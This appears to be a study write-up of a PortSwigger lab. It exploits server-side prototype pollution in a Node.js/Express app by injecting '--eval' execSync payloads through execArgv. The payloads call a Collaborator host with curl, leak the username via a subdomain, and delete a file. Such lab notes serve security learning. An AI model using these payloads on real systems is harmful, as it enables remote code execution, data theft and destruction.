---
title: "Remote Code Execution via Server Side Prototype Pollution | PortSwigger"
description: >-
  Remote Code Execution via Server Side Prototype Pollution notes for
  PortSwigger Web Security Academy labs, including exploitation workflow,
  payload testing, Burp Suite validation, and remediation cont
icon: code-branch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Remote Code Execution via Server Side Prototype Pollution

### Remote Code Execution via Server-side Prototype Pollution

#### Lab Context

* Application based on **Node.js** and the framework **Express**.
* Vulnerability: **server-side prototype pollution** because the application unsecuredly merges a user-controlled input into a JavaScript server-side object.
* Objective: To pollute `Object.prototype` in order to inject system commands which will then be executed by the server, then **delete** `/home/carlos/morale.txt`.
* Connection provided: `wiener:peter` (in this lab we already have high privileges and access to admin features).

#### Vulnerable Point of Entry: Address Update

The update address function accepts a JSON. / It can include pollution via `constructor.prototype` (proof that fusion is dangerous):

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "bgJz500ntJpShWGP0Lq8QWkZ3nvDb0BX",
  "constructor": {
    "prototype": {
      "test": "false",
      "json spaces": 1
    }
  }
}
```

<figure><img src="../../.gitbook/assets/{A110A476-C52E-4EBA-8666-BE17800929A6}.png" alt="" width="506"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{1BE9946C-010D-4784-89B3-830CB89FFC7D}.png" alt=""><figcaption></figcaption></figure>

#### Functionality

As an admin, a **Run maintenance jobs** button is visible.

When you click, the application performs tasks (e.g. cleanup) and displays:

* Database cleanup → success
* Filesystem cleanup → success

The client sends a similar JSON:

```json
{
  "csrf": "L7LME4ZyzauaCTOU9Nc4P0ZdaHHcCYYO",
  "sessionId": "bgJz500ntJpShWGP0Lq8QWkZ3nvDb0BX",
  "tasks": [
    "db-cleanup",
    "fs-cleanup"
  ]
}
```

And the server answers with:

```json
{
  "results": [
    {
      "name": "db-cleanup",
      "description": "Database cleanup",
      "success": true
    },
    {
      "name": "fs-cleanup",
      "description": "Filesystem cleanup",
      "success": true
    }
  ]
}
```

Key observation: in the background, it seems that a Node.js process launches these tasks via a **child/ process** mechanism.

#### Exploitation: Inject Node Arguments via `execArgv`

In Node.js, some executions can pass arguments to runtime via `execArgv`. / Idea: pollute `Object.prototype.execArgv` to inject a `--eval=...` that executes a system command via `child_process.execSync`.

```javascript
--eval=require('child_process').execSync('id')
```

Payload used (callback test to Burp Collaborator via `curl`):

```json
"__proto__": {
    "execArgv":[
        "--eval=require('child_process').execSync('curl https://m2pugey17it1s1cdpbfmc54tuk0co5cu.oastify.com')"
    ]
}
```

Then we trigger **Run maintenance jobs** to force the application to start the process that reuses `execArgv`.

<figure><img src="../../.gitbook/assets/{6C7A09B8-0D1A-4939-863D-64C5072F78DA}.png" alt=""><figcaption></figcaption></figure>

We do receive a request on the Collaborator → execution confirmed.

<figure><img src="../../.gitbook/assets/{357004E2-A11A-47DE-9808-4088989EB857}.png" alt=""><figcaption></figcaption></figure>

#### Context Verification: Exfilter `whoami`

You can exfil the user via a dynamic subdomain:

{% code overflow="wrap" %}
```json
"--eval=require('child_process').execSync('curl https://$(whoami).m2pugey17it1s1cdpbfmc54tuk0co5cu.oastify.com')"
```
{% endcode %}

Reception: `carlos`

<figure><img src="../../.gitbook/assets/{633F34DC-A198-4695-BFBE-B6A04D61C317}.png" alt=""><figcaption></figcaption></figure>

#### Final Step: Delete the Requested File

Clean pollution is sent with the removal command:

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "bgJz500ntJpShWGP0Lq8QWkZ3nvDb0BX",
  "__proto__": {
    "execArgv": [
      "--eval=require('child_process').execSync('rm /home/carlos/morale.txt')"
    ]
  }
}
```

Then we restart **Maintenance jobs** to trigger execution.

Expected result: `/home/carlos/morale.txt` file deleted and lab validated.
